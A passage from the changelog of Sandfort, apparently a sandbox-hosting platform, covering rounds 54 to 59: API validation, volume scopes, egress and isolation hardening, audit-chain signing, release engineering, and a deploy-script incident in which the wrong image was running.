- **Nginx configuration in the repository** (f12f70e). Static configuration with clean docs
  URLs and a not-found page; a new `nginx` target for redeploy.
- **Release page on the docs site** (574e1ab). See group 4.
- **Docs site output** (21f700e). Regenerated with the light scheme, not-found page, robots and
  sitemap.

2) API and volumes:
- **Soft volume size limit** (c834145). `SANDFORT_VOLUME_MAX_BYTES`: `over_limit` in
  responses; a read-write mount over the limit is rejected with `VOLUME_OVER_LIMIT`.
- **Read-only in the sandbox view** (dd44a76). `read_only` is in the mount view; upload to a
  read-only mount answers `READ_ONLY_PATH`.
- **Downloads** (dd44a76). Download responses carry `Content-Length` and `ETag`.
- **Capacity details** (dd44a76). The capacity details response does not contain the total values
  of the host.
- **Scratch volumes for image paths** (5f97253). Volume paths declared in the image
  get labeled per-sandbox scratch volumes instead of anonymous ones; `image_mounts` is in the
  sandbox view.
- **`mount_path` validation** (764b682). Visible text, normalized path, no system
  directories.
- **One form of reserved label** (764b682). Message without the "Value error" prefix; limits for the
  API key label.
- **Query guards on the remaining routes** (08145c1). Single-valued and known query parameters.
  The `in_use` conflict on volumes does not reveal sandbox IDs outside the scope.
- **Audit export trailer** (0b2f001). The REST audit export carries a signed head or a digest as a
  trailer; a repeated cascade value in the query answers 422.

3) SDK, CLI and admin:
- **SDK audit facade** (1027135, 63c7165). `audit` on `Client` and `AsyncClient` (list, iter,
  verify, export); strict payload validation, deeply frozen `details`.
- **CLI `audit` group** (fc53e21, 05029b0). `list`, `verify` and `export` over the SDK facade; list
  and export stream.
- **Volume labels and read-only mount in the SDK and CLI** (9d4a0cb). Labels on volumes;
  `VOLUME:PATH:ro` mounting; `read_only` in sandbox views.
- **CLI hints** (65c9035, 05029b0). Hint for exit 127; `exec` hint with an explicit
  shell; the download error names the remote reference; fix for absolute paths in the
  `cp` usage message; tilde paths in `cp`.
- **Sanitizer** (d039bbb). Masks the host after CJK sentence punctuation and `host:port#fragment`
  after a key-like separator.
- **`admin revoke-key`** (d8aac0f, 9a3ac9d). Revokes any key from the host; the 403 response and
  the `create-key` help name the fix for the platform admin; the error repeats only the key prefix;
  empty selectors are rejected.
- **`prod` preflight** (765e6bd, 58e9168). Collects configuration blockers in a single pass and
  prints them without a traceback; the gate names the egress override; the preflight is applied in the
  `serve` lifespan, the egress hint only in `prod`, findings are logged once.
- **`admin doctor`, parity with start gates** (1ed490c, 9a3ac9d). Rows for all gates, root
  on a shared kernel, host capacity, preflight details, a driver row and a final
  verdict line (also in JSON output).

4) Release:
- **Tag version in the image** (574e1ab). The image carries the baked-in tag version; allowed signers and
  fingerprint sit alongside the wheels; release page on the docs site.

5) TypeScript SDK (`sdk/typescript/`):
- **Tests** (7b4831d, 337ae34). Git push and pull tests follow the `remoteUrl` contract; the
  `create` body is checked against the OpenAPI schema; `abortableSleep` cleanup.
- **Pagination** (3df3515). Zero cursors, auto-pagination helpers, list filters.
- **`createSandbox` options** (a649410). Parity with `CreateSandboxRequest`.
- **Timeout, abort and retry** (7506e07). Per-request timeout, abort signal, bounded retry.
- **`deadlineMs`** (1e2a3d2). Total budget for attempts and pauses between retries.
- **Exports and status** (ffabcca, ea4c2d3). Runtime exports, `ValidationError`, `status()`, version
  stamp; internal helpers are not exported, `MAX_RETRIES` is exported.
- **Fixes after review** (78c052f, dafb447, d8b59c5, dbea6a6, 69d76ba, 1f8b2ab, 1c7b5b3,
  64bcf3b). The download body is read inside the resilience wrapper; `Retry-After` accepts only whole
  seconds or IMF-fixdate; fallback without `AbortSignal.any`; one list pass per `create` for
  named volumes; long wait polls follow the request timeout with option validation; label
  and snapshot lengths in code points; shared response decoding, `cause` on
  wrapped errors; shipping `LICENSE`, SPDX license identifier, no unresolvable source maps.
- **README** (4b261ea, 7f164b8, be3718e). Rewritten for the new options, pagination and retry; without
  internal jargon; the `VERSION` comment points to `tests/surface.test.ts`.

6) Documentation and spec:
- **Guide** (6cdb53e). Quick-start box for the CLI, key from the environment, wheel versions
  derived from the tag, release signature; a section on volumes.
- **Spec and site output** (d90b362). Regenerated OpenAPI spec and docs site for round 59.
- **CHANGELOG** (138c591). Round 59 section.

#### Round 58 (after tag `v0.1.0-beta.59`)
Items were committed to main after tag `v0.1.0-beta.59`, by group: persona findings, audit
of isolation, release engineering, documentation and site. Each is derived from the titles in
`git log v0.1.0-beta.59..HEAD`. Items the operator sees are marked with "(operator)", and changes
that break existing calls with "(BREAKING)".

**Isolation audit (2026-11-10).** The isolation audit (opus) produced 0 CRITICAL, 5 HIGH, 6 MEDIUM and
9 LOW findings. All were resolved in this round; the items are in group 2.

**Changes that break existing calls (BREAKING):**
- **Git push and pull with a credential require `remote_url`** (772555e, cd02319). The token is bound to
  the URL supplied by the caller; a call with a credential and without `remote_url` no longer passes. TypeScript
  SDK requires `remoteUrl` with a git credential.
- **Mounting a volume requires volume scopes** (b07bc7b, 1e87787). A key without the matching
  scope cannot mount a volume; a key bound to a label mounts only its own volumes.
- **Label bounds** (ea2c856, 86f5939). Sandbox labels have bounds and are rejected with a plain
  message; `null` labels are documented.
- **Key revocation no longer cascades by default** (cb27626, 69ac1da, 9aee657). The cascade is
  explicit, with a preview of dependent keys (the SDK and CLI give a hint about dependent keys);
  keys created by another key are limited by the creator's expiry.

**Operator obligations in `prod` (operator):**
- **Host capacity** (63de6be): the host capacity gate is a new required setting.
- **Egress probe** (f46517e, 0508104): the canary probe replaces the confirmation flag; the confirmation becomes
  an explicit override.
- **Egress settings** (ba9c03a, 5b3f2ce, 8d68d27): token expiry, allowed registries and the network
  of the build are read from settings.
- **Key for the keyed audit chain** (56b8f8d): the HMAC chain requires a key.

1) Persona findings:
- **CLI option `--stop-cause` and SDK argument `stop_cause`** (3b518d2, f0af6dc). Hints for the stop
  cause; the list help wraps normally.
- **Repeated options and parameters** (3b518d2, e312df4). A repeated single-value list option in
  the CLI is a usage error; a repeated single-value query parameter is a 422 on every route.
- **Cursors** (69d2593, d141f36). The cursor carries the resource and filter on every list route; the rejection
  names the filter fields that differ.
- **422 shape for the label filter** (879ed23). All label filter rejections share the same shape
  of the `details` item.
- **Invalid UTF-8 in the body** (1503088). A JSON body with invalid UTF-8 gets the standard 422 response.
- **Sanitizer** (36e4025, a4618ce). Finds the host after separators and CJK punctuation;
  credential masking is limited to uncut text; truncated credentials after a noisy
  prefix with encoded or Unicode colons are dropped.
- **Messages and hints** (030ecac, f0af6dc). Singular for byte, wording for control characters,
  message for the profile key.

2) Isolation audit:
- **Empty egress allowlist = block-all** (7184968, b22d93a). An empty list blocks the entire network and
  is described in the help.
- **Host guard on the allowlist bridge** (1d37123, 5f00e8f). Interface checks, honest resume
  messages, return forward limited by ports, derivation of the proxy port.
- **Git credentials bound to the caller's URL** (772555e). See BREAKING.
- **Build runtime and root-on-runc gate** (4ce3994, 14d9e01, 423fd3e). `prod` requires a build
  runtime and the Docker driver; builds are limited; `prod` rejects root on `runc` without remap;
  minimum `runc` version; tier family validation.
- **Egress probe as a gate** (f46517e, 0508104). The probe does not fail startup, has a timeout, a positive
  control and cleanup.
- **Fixed bridge names** (00e62e0, b22d93a). The bridge name warning is given once, with
  operator overrides; the k8s kit has no preset egress confirmation.
- **Egress proxy** (70ac88a, 9b706f0, ba9c03a, 5b3f2ce, 4d1d645). Rejected CIDRs and
  interface enumeration, allowed ports, a per-sandbox connection cap, global and pre-auth
  caps, idle timeout, bounded token expiry, legacy tokens accepted across the upgrade, expiry
  derived from the auto-delete horizon, re-mint on reset; start does not re-mint (documented).
- **Volume labels and scopes** (86f5939, 1e87787, b07bc7b, 636b604). Labels on volumes with
  a filter; scope on get and delete; safe filter keys.
- **Read-only mount** (1e87787, 5b3f2ce). Read-only mounting reaches the driver.
- **Docker client without the operator's logins and allowed registries** (d891c2f, 8d68d27). The policy
  of allowed registries also applies in builds; doctor shows the registries and the build network.
- **Preview cookie `__Host-`** (4aba826). Secure cookie with the host prefix.
- **Keys bound to the creator and explicit cascade** (9aee657, cb27626, 69ac1da). See
  BREAKING.
- **Per-org log budget** (19ee5ec, 7d23f01). Command log budget per org; sessions
  write logs under their own org, `org_id` is required.
- **Keyed HMAC audit chain and signed export head** (56b8f8d, fe3a68e). Acceptance
  of unsigned rows; an unsigned tail is a finding when the key is set; byte comparison.
- **Operator policy** (63de6be). Enforced `block network`, default
  org quotas, host capacity gate, host-wide admission lock.
- **`admin doctor` command** (87d358e). Checks the host and settings against the `prod` gate.

3) Release engineering:
- **Release script** (8a4a4f0). The script in the repository builds a wheel with SSH-signed sums,
  allowed signers and a release guide.
- **Version from the git tag** (6abcdb6). `setuptools-scm` (form `0.1.0bN`); build info reports
  the installed version.
- **Image on GHCR** (a9dfefd). CI builds and publishes the API image on the release tag.
- **BUILD_SHA in the image** (8ba4ab2, cb0e78e). The image carries a baked-in build sha and labels; the status route
  reports `image_sha` and `build_matches_image`.
- **Deploy by image** (8ba4ab2). Deploy by image reference with a check of the revision label and a target
  for rollback.
- **Node-setup for gVisor** (868fce4, 5c8aa59). Installation from a per-architecture tarball with
  helper binaries; the hash is pinned, with an explicit escape for unpinned.

4) Documentation and site:
- **Security and isolation pages published** (ca0a77d, aaa29ed): links to the published
  pages, softer wording for `microvm`, key and expiry, build gate, volume labels,
  log budget.
- **Release page** (c6cf37c): versions from tags, image provenance, rollback.
- **Operations additions** (634b8e0): doctor, host script flags, egress settings, production
  gate, policy settings.
- **K8s and compose kits** (4527fca, 6e780c2): follow the egress probe, root-on-runc gate, capacity
  of the host and the keyed audit chain; egress design and a deploy note.
- **Spec and site output** (4279e1d, d6ee7a4, 7c24ccb): regenerated OpenAPI spec (volume labels,
  read-only mount, label bounds, cascade) and docs site output; tests follow the behavior of the round
  (c74f968).

#### Round 57 (after tag `v0.1.0-beta.57`)
Items were committed to main after commit 8952716, by group: CLI and SDK, sanitizer, API,
docs site and deploy, documentation. Each one is derived from `git log 8952716..HEAD`. Items that
the operator sees are marked with "(operator)".

**Incident 2026-11-10.** The previous deploy script (`deploy/redeploy-beta.sh`) restarted
the API container on the old image, while the status route already showed the new sha: it did not
build the image, so `SANDFORT_BUILD_SHA` wrote the new commit onto the old image. As a result,
`v0.1.0-beta.55` and `v0.1.0-beta.56` actually ran server code from `v0.1.0-beta.54`, although
`build_sha` in `GET /v1/status` showed the new commit. Fixed in 8952716 (outside the scope of this
round): the script now builds the image, runs migrations and compares the `paths` of the live OpenAPI spec with
the committed `openapi/sandfort.v1.json`; if they differ, the deploy aborts with an error. Until then,
`build_sha` must not be taken as proof of the code that is running.

CLI and SDK:
- **Option `--stop-cause` for the list and SDK argument `stop_cause`** (cd0a8c8, 054bfc4). The CLI list
  of sandboxes accepts a filter by stop cause only as the `--stop-cause` option (there is no positional
  argument: `sandbox list requested` is an unexpected extra argument); the SDK takes a named
  argument `stop_cause`; the list help is more readable. Shared list
  parameters in the SDK carry `stop_cause`, the list help has no orphaned line, and the causes in the CLI are tied to
  the literal from the SDK.
- **Hints and messages** (70a3870, 801714a, 2671313). New hints for a character, invisible characters and
  bytes that do not decode; a message for a name consisting only of escape sequences; a profile
  key with surrounding spaces is rejected; keys consisting only of invisible characters from
  older profiles; singular in the file count. The empty name check agrees with the sanitizer on
  interrupted sequences, and the test expectations follow the hints for the character and the code point.
- **Escape sequences** (01b5271). Short ESC sequences and C1 CSI with parameters count as
  an empty name; C1 CSI with a final byte is empty.

Sanitizer (`cli/src/sandfort_cli/`):
- **Hosts and punctuation** (9215d59). The sanitizer handles IDNA dots and Unicode punctuation
  in hosts, a space after the @ sign and closing brackets after numeric fragments.
- **Performance** (88a282d). The backward host search converts only the tail of the string; helper functions for
  hosts are in their own module (`sanitise_hosts.py`); docstrings state the trade-offs.

API:
- **Repeated query parameters** (af5dea1, a49fcc9). A repeated `stop_cause` or `state` is a 422;
  after a49fcc9 the same applies to every single-value list parameter that is repeated.
- **Label filter and cursor** (9d533b4). Label filter rejections have a single 422 shape; the cursor
  is bound to the filter under which it was issued.
- **`max_bytes` and preview token** (47edaf3). One message for the `max_bytes` limit; the preview token
  requires a running sandbox.

Docs site and deploy:
- **(operator) `security` and `isolation-tiers` pages published** (086d6ab, 9e6052a). The docs
  site now publishes both pages, with cards; the footer is built from the page list; the dead
  link to the governance page was removed; the build test covers all pages.
- **(operator) Deploy script ships the new pages** (9e6052a). `deploy/redeploy-beta.sh`
  includes `security` and `isolation-tiers` in the docs site delivery.

Documentation (0440796, f6f68ec, 337b718, 903a16b, 120bd5c): the guide describes bytes in `cp`,
CLI usage errors, the `--stop-cause` option (without a positional argument) and the 422 for a repeated
query; seccomp under `runsc` is stated more precisely, with the seccomp profile of the API pod and caveats in the tier
table (f6f68ec, 903a16b); sanitizer rules for hosts in any script, numeric
fragments, bare credential and trade-offs (337b718); an aligned sentence about isolation and
wording for `runsc`,
`api_key` error shapes, `stop_cause` in the list summary, links to published pages and the rule
for an empty user in a credential (120bd5c). Regeneration of the docs site output: e56dd01.

#### Round 56 (after tag `v0.1.0-beta.55`)
Items were committed to main after tag `v0.1.0-beta.55`, in commit order: validation
of requests (01eb734), `stop_cause` surfaces on the server (6664319), CLI usability (8d36ba7), `cp`
(de21bdf), spec regeneration (0480996), sanitizer (dc09c4e) and two documentation items
(a50372f, 1415d9f). Each one is derived from the diff of the listed commit.

Changes the operator sees:
- **Audit rows for automatic stop and delete have `actor_type` `system`** (6664319). The row
  `sandbox.auto_stopped`, which is written by the idle timer, previously carried `actor_type` `api_key`;
  it now carries `system` when there is no `actor_id`. The same change (helper function `record` in the service
  for jobs, `src/sandfort/services/sandbox_jobs.py`) also applies to `sandbox.auto_deleted`: that row
  now says `system` as well. Older rows are not changed.
- **New list filter `stop_cause`** (6664319; spec 0480996). `GET /v1/sandboxes?stop_cause=<vrednost>`
  takes a single value (`requested`, `auto_stop`, `container_exited`, `oom_killed`, `unknown`);
  an unknown value is a 422. It combines with `state`, `label`, `order` and `cursor`. The parameter is in
  `openapi/sandfort.v1.json` as an enum.
- **Spec regenerated** (0480996): a mechanical export of the application, without manual edits; the diff adds only
  the query parameter `stop_cause`. The fields from 01eb734 that do not accept JSON `true`/`false` as a number
  did not change the exported spec.

Changes clients see:
- **Request validation** (01eb734). A label key consisting only of spaces and invisible
  format characters is rejected. The fields `port` and `ttl_seconds` (preview) and `timeout_s` (sessions and code
  contexts) do not accept JSON `true`/`false` as a number. Inline `max_bytes` when downloading a file
  accepts only digits, at least 1 and at most the default handler limit; larger or differently
  written values are 422.
- **`stop_cause` in 409** (6664319). A 409 `CONFLICT` response with reason `no_container` (exec and
  other toolbox calls on a sandbox without a container) carries `details.stop_cause` while the sandbox is `stopping` or `stopped`, along with
  `details.state`; the value is the one shown by the sandbox object, so it is `unknown` when the cause is
  unknown (a row without a cause). In other states, including `destroying` and `destroyed`, the key is
  omitted (cf329f1). An invalid label filter in the list is a 422 (`UNPROCESSABLE`).
- **CLI** (8d36ba7). `sandfort key create --help` lists the scope names; the hint with a 409 on exec
  ends with "stopped because: <cause>" when the server knows the cause; `--wait-timeout` gives the same hints
  as integer options; the message about a corrupted profile reads `api_key in <putanja> <problem>`;
  label keys in tables are sanitized; a repeated label key is a usage error, not a silent
  last-wins.
- **`sandfort cp` reports the bytes of the copied files** (de21bdf), not the archive size.
- **Sanitizer** (dc09c4e): masks hosts with non-ASCII letters before the query (`café?token=...` is
  masked as `what?x=1`), short numeric fragments remain (only ASCII digits, at most six, e.g.
  `feature#12`; if a scheme (`://`) precedes the anchor, at most three digits remain, so a verification
  link with a six-digit code is masked), and a bare userinfo (`user:secret@host:8443`, also with an empty user) is masked.
  SOS inside credentials was already removed before (`cli/src/sandfort_cli/sanitise.py`), so this is not
  a new behavior change.
- **Documentation** (a50372f, 1415d9f): only
  `marketing/pilot/beta-connect-guide.md`, `docs/operations.md`, `docs/security.md`,
  `docs/isolation-tiers.md` and `CHANGELOG.md`, no code changes. Guide: the response to the WebSocket
  handshake (422 for a rejected path or query, 400 from the edge for NUL), 409 `CONFLICT` "modified
  concurrently", `stop_cause` filter and an audit query for repeated exits, description of the isolation tiers.
  Security: section 1 describes three tiers and the tier map; section 2 lists
  `SANDFORT_ENFORCE_DISK_QUOTA`. Operations: audit row `system`, `stop_cause` filter, names
  of CLI variables.
- **Review fixes** (in commit order). Code: cf329f1 (409 `no_container` reports the visible
  `stop_cause`), dd0d796 (`stop_cause` filter in SQL; a label key made only of spaces is rejected),
  0955754 (module for text checks; letters that look empty count as invisible; dead
  branch for the displayed name removed), db77289 (test: `max_bytes` over the limit gives 422 on
  file download), 4a71164 (`cp` tests count file bytes; a report hint with every
  profile key error), dd2e8b1 (CLI modules for numbers and escapes; hint for the underscore;
  docstring of the pair parser; merged label cleanup), b267353 (sanitizer: the host string accepts
  combining marks; the numeric fragment exception is limited by space, punctuation and scheme),
  4ebf3e0 (sanitizer: restricted pattern for a bare credential; an empty user requires a port, a host with
  a dot or in brackets; coverage of break characters). Documentation: eb4d713 (corrected
  CHANGELOG for round 56, more precise `auto_deleted`, drift filter and `no_container` in operations),
  32990c0 (guide without first-person notes, WebSocket wording per observation on the beta, filter
  for drift, `no_container` and `expected_version` details, a paragraph on the CLI hint, seccomp per set,
  c3f84b4 (seccomp per deployment set, tier settings in the checklist,
  capabilities on all three tiers, simpler isolation wording).

#### Round 55 (after tag `v0.1.0-beta.54`)
All items were committed to main after merge commit `81d1241` (round 54), in the order of the
commits: one documentation item for decision D2 (a971c60), two driver commits (a96410f and the
fix 6304aa7), one commit for deployment scripts (4de92ed) and a documentation item that
corrects the documents after the code (1b04004). Each is derived from the diff of the named commit.
`openapi/sandfort.v1.json` is not changed.

Changes the operator sees (server startup behavior and node scripts):
- **The production gate is active on compose** (4de92ed). `deploy/compose.prod.yml` has until now
  set `SANDFORT_ENV: prod`, and the server does not read that variable; the production switch is
  `SANDFORT_ENVIRONMENT`. The old variable was ignored, so the compose deployment ran
  without production checks. The file now sets `SANDFORT_ENVIRONMENT: prod`, so as of this release
  the isolation check at startup, the egress rules acknowledgement (`SANDFORT_EGRESS_ACKNOWLEDGED`),
  the mandatory `SANDFORT_WEBHOOK_SECRET_KEY` and https-only webhooks apply. A compose host that
  previously started without them refuses to start until that is met. The Kubernetes kit already set
  `SANDFORT_ENVIRONMENT` and is not changed here.
- **The finding about the daemon default runtime is a warning everywhere** (a96410f, 6304aa7). When `docker
  info` reports a default runtime that no tier uses (a tier mapped to an empty runtime
  counts as the default), the server writes a warning to the log at startup: "default runtime ...
  is not among the configured sandbox runtimes ...; tenant image builds run on it (advisory only:
  logged as a warning, never refuses startup until a separate require flag exists)". It never
  refuses startup, in neither `prod` nor `dev`.
- **The user-namespace remap finding** (a96410f, 6304aa7): "user-namespace remapping: not active
  on the daemon (userns-remap in daemon.json); container root maps to host root except for tiers that
  opt out per container". In `prod` it refuses startup only with `SANDFORT_REQUIRE_USERNS_REMAP=true`; without
  that it is written as a warning ("isolation advisory (does not refuse startup)") on every
  startup. Outside `prod` it is written as a tolerated finding. If `docker info` does not list `name=userns`,
  remap is considered not active.

#### Decision D2 and documentation before code
- **Documentation: decision D2** (a971c60): only `.context/decisions.md`, `docs/architecture.md`,
  `docs/security.md`, `docs/operations.md` and `docs/isolation-tiers.md`, no code changes. The decision on
  isolating the Docker socket: image builds do not run on bare runc, `docker0` is filtered, the `container`
  tier is explicitly mapped to runc when the daemon runtime is gVisor, remap with an exception for
  Kata, authorization plugin, then node agent. The text was written before the code and claimed that the settings,
  opt-out and flags do not exist yet; the item "Documentation: D2 after code" below corrects that.

#### Driver and settings
- **Driver: cgroup parent, per-tier userns and daemon facts** (a96410f): three new
  settings in `src/sandfort/config.py`.
  - `SANDFORT_CGROUP_PARENT` (empty by default): the cgroup parent of every sandbox container;
    empty leaves Docker's default.
  - `SANDFORT_USERNS_HOST_TIERS` (default `microvm`): a comma-separated list of tiers whose
    containers are created with `userns_mode="host"`, because Kata does not work in a remapped namespace.
    Spaces and capital letters are ignored, duplicates are merged, an unknown tier is an error when loading
    the settings. An empty (set) value removes the exception for all tiers.
  - `SANDFORT_REQUIRE_USERNS_REMAP` (off by default): in `prod` it refuses startup without remap.
  - The capabilities report (`DockerCapabilities`) gets three fields from `docker info`: `userns_remap`
    (`name=userns` among `SecurityOptions`), `default_runtime` and `cgroup_driver`.
  - Legacy single-runtime mode: when `SANDFORT_CONTAINER_RUNTIME` is a Kata runtime without a tier
    map, Kata is on the `container` tier, which is not in the default exception list. On a remapped
    daemon, set `SANDFORT_USERNS_HOST_TIERS=container`.
- **Driver: findings reach the startup gate, warnings, slice name check** (6304aa7):
  - `isolation_gaps` now passes the settings along, so the remap finding really enters the gate; previously
    the findings from a96410f did not reach `check_isolation`.
  - The default runtime finding is separated into advisory findings (`advisory_findings`) that are
    only logged; the finding text now says it is advisory.
  - `SANDFORT_CGROUP_PARENT` must be a systemd slice name: letters, digits, `_`, `.`, `@`, `:`, `-`,
    ending in `.slice`, without `/`, without `..`, without spaces and control characters. Previously only
    a space was checked. Any other value fails loading of the settings.

#### Deployment scripts
- **Deploy: node flags, `docker0`, production variable name** (4de92ed):
  - `deploy/node-setup.sh`: new optional flags `--default-runtime-runsc`, `--userns-remap`,
    `--live-restore` (they merge `default-runtime`, `userns-remap` and `live-restore` into `daemon.json`;
    the first two require a Docker restart) and `--with-slice` (creates and enables `sandfort.slice`). The smoke
    test for `kata` runs with `--userns=host` when remap is active. `--check` and the final report
    print the default runtime, the remap state and the live-restore state. `--rollback` does not remove the slice
    (nor the installed binaries).
  - `deploy/host-setup.sh`: the default bridge `docker0` (variable `SF_DEFAULT_BRIDGE_IFACE`),
    on which image builds run, enters the same two iptables hooks (egress and host guard) as
    `sf-net`, for IPv4 and IPv6.
  - `deploy/compose.prod.yml`: `SANDFORT_ENV` replaced with `SANDFORT_ENVIRONMENT` (see the first
    item above).

#### Documentation after code
- **Documentation: D2 after code** (1b04004): only
  `docs/architecture.md`, `docs/security.md`, `docs/operations.md`, `docs/isolation-tiers.md`,
  `.context/decisions.md`, `CHANGELOG.md` and `marketing/pilot/beta-connect-guide.md`, no code
  changes.
  - Paragraphs that claimed the driver does not set the userns mode, that no setting feeds the
    cgroup parent, that the self-check does not read userns and that opt-out does not exist are replaced with the state
    from the code: three settings with names, default values and validation, per-tier opt-out, daemon
    facts, the texts of both findings and the gate rules.
  - `docs/operations.md`: the `node-setup.sh` flags, `docker0` in `host-setup.sh`, a note on the
    legacy single-runtime mode, the expectation that the `microvm` tier check passes and
    two-step enabling (deploy with the flag off, check the warnings and one
    sandbox per tier, then enable), and a correction of the compose variable description.
  - `.context/decisions.md`: the consequences of decision D2 list commits a96410f, 4de92ed and 6304aa7.
  - `CHANGELOG.md`: this round and the real hash (318e3f2) of the previous documentation item of round 54.
  - Guide: one paragraph in the "Isolation tiers" section saying that the hosted beta moves to gVisor for
    image builds and enables remap, without a date and without a claim of stronger isolation than the microVM
    services.

#### Round 54 (after tag `v0.1.0-beta.53`)
All items were committed to main after commit `14dd64f` (round 53), in commit order:
one documentation accuracy fix, five server fixes, six CLI fixes, the `stop_cause` feature
(four commits: server, spec and SDK model, CLI, SDK types) and two documentation items (a037e1f and
318e3f2). Each is derived from the diff of the named commit. The spec
`openapi/sandfort.v1.json` was regenerated only in 8bd0ad9; ebbbb97 changes route descriptions and limits, but
does not touch the spec (see its item).

Changes that scripts can see:
- The sandbox object (REST, `SandboxInfo` in the Python SDK and the `--json` output of the CLI) has two new
  fields that can be `null`: `stop_cause` (the reason for stopping, `null` except in the states `stopping` and
  `stopped`) and `stopped_at` (the time of stopping, `null` except in the state `stopped`) (8bd0ad9).
  Existing fields do not change.
- The database schema gets the column `sandboxes.stop_cause` (migration `0020`, nullable `Text`, no
  backfill). Before starting the new version, `alembic upgrade head` is run (0aef00c). A sandbox
  stopped before the migration shows `stop_cause` as `unknown`.
- The payload of `sandbox.*` events (webhook) has the key `stop_cause` next to `reason` and `error_code`; except in
  `sandbox.stopped` the value is `null` (8bd0ad9). The audit rows `sandbox.stop`,
  `sandbox.auto_stopped` and `sandbox.drift_detected` (with `stopped_unexpectedly`) have
  `details.stop_cause` (0aef00c).
- `GET /v1/sandboxes/{id}/logs?since=` with the value `nan`, `inf` or `-inf` responds with 422 and the type
  `finite_number` and the message "Input should be a finite number of seconds"; status 422 and `loc`
  `["query", "since"]` are as before (479bfc7).
- `POST /v1/org/members` with a `display_name` that is empty after trimming spaces, has a control
  character or contains only spaces and invisible format characters responds with 422 `VALIDATION_ERROR`; previously
  only the length limit of 1 to 255 applied (479bfc7).
- The filter by labels (`labels` on list routes, `--label`) no longer breaks the whole query when a
  sandbox row stores NUL or a lone surrogate in labels: such a row is omitted from the filter results
  (0f977f2). New administrator rule for the repair: `repair-labels`.
- A request with JSON `true` or `false` on any numeric body field responds with 422
  `VALIDATION_ERROR` with the type `number_not_bool`; the rule now also applies to `max_sandboxes` of a key,
  `size_bytes` and `max_bytes` (fs), `depth` (git clone), `timeout_s` (exec and code-run) and `rows` and
  `cols` (PTY create and resize) (ebbbb97).
- `PUT .../toolbox/fs/upload` with `size_bytes` in the query that is not a plain string of decimal digits
  (`10.0`, ` 10 `, `+10`, `1e1`) responds with 422 and the type `int_parsing`; previously the looser parsing read
  `10.0` and ` 10 ` as 10. The limit is `0` to `MAX_UPLOAD_BYTES` (268435456) (ebbbb97).
- `GET /v1/audit-events` with both `from` and `to`, where `to` is not after `from`, responds with 422
  `UNPROCESSABLE` with the message "`to` must be after `from`" (same as export); previously it responded
  with an empty list (ebbbb97).
- A URL path with invalid UTF-8 or an encoded lone surrogate (`%FF`, `%ED%A0%80`)
  is rejected before routing with 422 (`loc` `["path"]`, types `invalid_utf8` and `surrogate_in_string`);
  previously it was decoded with U+FFFD and routed. A WebSocket handshake with such a path or query gets
  the same 422 response when the server supports the ASGI extension `websocket.http.response`, otherwise it is closed
  before accepting as before (ebbbb97).
- CLI `sandbox create --mount` with an invalid value (no colon, empty volume id or path,
  a value of only invisible or control characters) is a usage error with exit 2;
  previously it exited with 1 (15d3c1f). The value is checked before the other options and before login.
- The CLI rejects locally (usage error, exit 2, no request) empty or only invisible or
  control values of the options `--scope` (`key create`), `--snapshot` and `--egress` (`sandbox create`),
  `--state` (`sandbox list`), `--cwd` (`exec`), `--session` (`cmd start`), `--name` (`snapshot
  build`) and `--output` (`snapshot export`); a name of only control characters is now empty, like a name
  of only invisible characters (15d3c1f).
- CLI `exec <sandbox> -t 5 ls` (an exec option after the sandbox name) is a usage error with exit 2 and
  a hint, instead of `-t` becoming the command; a program whose name starts with a dash goes after `--`
  (15d3c1f, narrowed in 0a5780b).
- Addition to `repair-labels`: a valid key always keeps its name, and the server writes a warning to the log when the
  label filter skips rows (9624b2e, 0822a62).
- CLI: a profile whose `api_key` field is present but is not a JSON string or is empty gives a usage
  error (exit 2) with the profile name instead of `not logged in` (fccbcad).
- CLI: the REASON column in `sandbox list` shows `stop_cause` when the sandbox has neither `error_code` nor
  `error_reason`; the field display has new rows `labels`, `stop_cause` and `stopped_at` (abcd019,
  fb46163).

- **Documentation: removed claims about unimplemented fs and git operations, recounting of the API,
  corrected statuses and facts about competitors** (82b3c14): documentation only, no code changes;
  changes in `README.md`, `context/icp-personas.md`, `context/metrics-snapshot.md`,
  `context/positioning.md`, `docs/architecture.md`, `docs/egress-allowlist-design.md` and
  `docs/scim-design.md`.
  - `README.md`: the feature list names `reset`, egress allowlist, warm pool, snapshot export, SCIM
    Users and code contexts; fs without permissions, search, find and replace, git without branch and checkout
    (described as nonexistent); `PATCH` and `DELETE` on `/v1/org/members`; the TypeScript SDK as a subset.
  - `docs/architecture.md`: the toolbox routes table has the marks "NOT IMPLEMENTED (design only)" and
    a note on the implementation state; the design documents for egress allowlist and SCIM get a section
    "Implementation status" (2026-11-10).
  - `context/metrics-snapshot.md`: 86 HTTP operations across 67 paths (counted 2026-11-10, HEAD
    14dd64f); `context/positioning.md` and `context/icp-personas.md`: corrected facts about
    competitors and statuses.
  - The header of `context/metrics-snapshot.md` got a sentence about the recount twice in this commit;
    that is corrected in the documentation item of this round.
- **Server: label filters survive a lone surrogate in the database; administrator command for
  repair** (0f977f2): changes in `src/sandfort/admin_cli.py` and
  `src/sandfort/db/repositories/sandboxes.py`, new `tests/test_sandbox_labels_r54.py`.
  - `label_match()` builds the filter condition so that a `CASE` singles out rows whose raw label JSON contains a
    `\u` escape that Postgres cannot convert to text (NUL or a lone surrogate from the time before the guard from
    round 53); for such a row the extraction by key (`->>`) is not evaluated, the row does not match the
    filter, and the query is not interrupted. The same applies to counting in the scope of a key with labels
    (`count_in_scope`). The regular expression is the same for Postgres (`~`) and SQLite (`REGEXP`); a valid pair of
    surrogates (emoji) and an escaped backslash are not matched.
  - `sandfort-admin repair-labels [--org ORG_ID] [--dry-run]` (in code
    `python -m sandfort.admin_cli repair-labels`): replaces lone surrogates and NUL in stored
    labels (keys and values) with U+FFFD, in all states including `destroyed` and standby
    rows. `--org` limits it to one org (an unknown id is an error, exit 1), `--dry-run`
    only reports rows. It prints the id of each changed sandbox, then `repaired labels of N
    sandbox row(s)` (`would repair ...` with `--dry-run`). A key that the repair changes and that collides
    with another key gets an additional U+FFFD; a valid key that the repair does not change always keeps
    its name, regardless of order (fix in 9624b2e; the original sentence "a key that collides after the
    repair gets an additional U+FFFD" held only partially). Only `labels` and `version` are changed; audit rows are neither read nor written, so the
    audit chain stays identical, and the repair is not recorded in the audit.
  - Changed files: `src/sandfort/admin_cli.py`, `src/sandfort/db/repositories/sandboxes.py`,
    `tests/test_sandbox_labels_r54.py` (new).
- **Feature: `stop_cause`, the reason a sandbox stopped** (four commits: 0aef00c,
  8bd0ad9, abcd019, 9e69291). Values: `requested`, `auto_stop`, `container_exited`, `oom_killed`
  (reserved, no path sets it) and `unknown` (never stored; the API shows it instead of
